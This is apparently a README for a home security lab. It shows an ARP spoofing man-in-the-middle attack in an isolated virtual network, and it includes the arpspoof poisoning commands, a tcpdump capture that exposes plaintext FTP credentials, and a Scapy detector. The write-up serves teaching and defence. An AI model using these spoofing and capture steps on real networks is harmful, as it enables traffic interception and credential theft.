# ARP Spoofing MITM Attack and Detection Lab

A hands-on demonstration of an ARP spoofing Man-in-the-Middle (MITM) attack on an isolated virtual network, including interception of plaintext credentials and a custom Python/Scapy detection script.

## Objective

Simulate how an attacker can abuse ARP's lack of authentication to position themselves between two machines on a network, intercept their traffic, and extract plaintext credentials — then detect that same attack in real time with a custom script.

## Lab Topology

All VMs run on an isolated VirtualBox Host-Only network (`192.168.56.0/24`), with no connection to any real network.

| Role | VM | IP Address |
|---|---|---|
| Attacker | Kali Linux | 192.168.56.101 |
| Server (victim) | Metasploitable 2 | 192.168.56.103 |
| Client (victim) | Cloned Kali Linux | 192.168.56.104 |

```
   Client-VM (.104)  <----->  Metasploitable (.103)
                normal traffic

                    becomes:

   Client-VM (.104) <--> Attacker Kali (.101) <--> Metasploitable (.103)
```

ARP has no built-in authentication — any device can claim to own any IP address, and others will believe it. This lab exploits that to redirect traffic through the attacker, who forwards it transparently (IP forwarding enabled) so neither victim notices anything changed.

## Methodology

**1. Baseline ("before") state** — `arp -a` recorded on all three VMs, confirming correct IP-to-MAC mappings before any attack.

**2. Enable IP forwarding** on the attacker machine, so redirected traffic continues to its real destination instead of being dropped:
```bash
sudo sysctl -w net.ipv4.ip_forward=1
```

**3. Launch the ARP spoofing attack** — two simultaneous `arpspoof` sessions, poisoning both victims at once:
```bash
sudo arpspoof -i eth0 -t 192.168.56.104 192.168.56.103   # lie to Client
sudo arpspoof -i eth0 -t 192.168.56.103 192.168.56.104   # lie to Metasploitable
```

**4. Confirm the attack ("after" state)** — `arp -a` on both victims now shows the attacker's MAC address (`08:00:27:d1:f8:5d`) where the real peer's MAC used to be.

**5. Intercept traffic** — capture with `tcpdump` while the Client logs into Metasploitable's FTP service:
```bash
sudo tcpdump -i eth0 -w capture.pcap host 192.168.56.103 or host 192.168.56.104
```
Opened in Wireshark (`ftp` filter), the plaintext login was fully
visible:
```
USER msfadmin
PASS msfadmin
230 Login successful.
```

**6. Detect the attack** — a Scapy-based script (`arp_spoof_detector.py`, included in this repo) passively watches ARP replies and alerts when an IP address suddenly claims a different MAC than it did before:
```bash
sudo python3 arp_spoof_detector.py -i eth0
```
Sample output once the attack started:

Learned mapping: 192.168.56.103 -> 08:00:27:19:c3:03
POSSIBLE ARP SPOOFING DETECTED
  IP address: 192.168.56.103
  Previously at MAC: 08:00:27:19:c3:03
  Now claiming MAC: 08:00:27:d1:f8:5d

Full script: [`arp_spoof_detector.py`](./arp_spoof_detector.py)

## Results

| Stage | Outcome |
|---|---|
| Baseline ARP tables | Correct on all machines |
| ARP spoofing attack | Both victims' ARP tables successfully poisoned |
| Traffic interception | Confirmed via Wireshark capture |
| Credential exposure | Plaintext FTP username/password captured |
| Detection script | Flagged the MAC change in real time |

## Screenshots

- `screenshots/before-arp-tables.png`
- `screenshots/arpspoof-running.png`
- `screenshots/after-arp-tables.png`
- `screenshots/wireshark-ftp-credentials.png`
- `screenshots/detector-alert.png`

*(add images to a `screenshots/` folder and reference them above, e.g.
`![After ARP poisoning](screenshots/after-arp-tables.png)`)*

## Real-World Defenses

- **Static ARP entries** on critical hosts (doesn't scale, but effective)
- **Dynamic ARP Inspection (DAI)** on managed switches, validating ARP against a trusted binding table
- **Port security** restricting which MACs are allowed per switch port
- **Encryption** — the real fix: SSH/SFTP/TLS instead of Telnet/FTP means an attacker in the middle only sees unreadable ciphertext
- **ARP monitoring** — tools like `arpwatch`, or scripts like the one in this repo, catch the attack as it happens

## Tools Used

VirtualBox · Kali Linux · Metasploitable 2 · `arpspoof` (dsniff) · Wireshark / tcpdump · Python 3 + Scapy

## Disclaimer

Performed entirely in an isolated virtual lab for educational purposes. Never run ARP spoofing or traffic interception on a network you don't own or have explicit authorization to test.
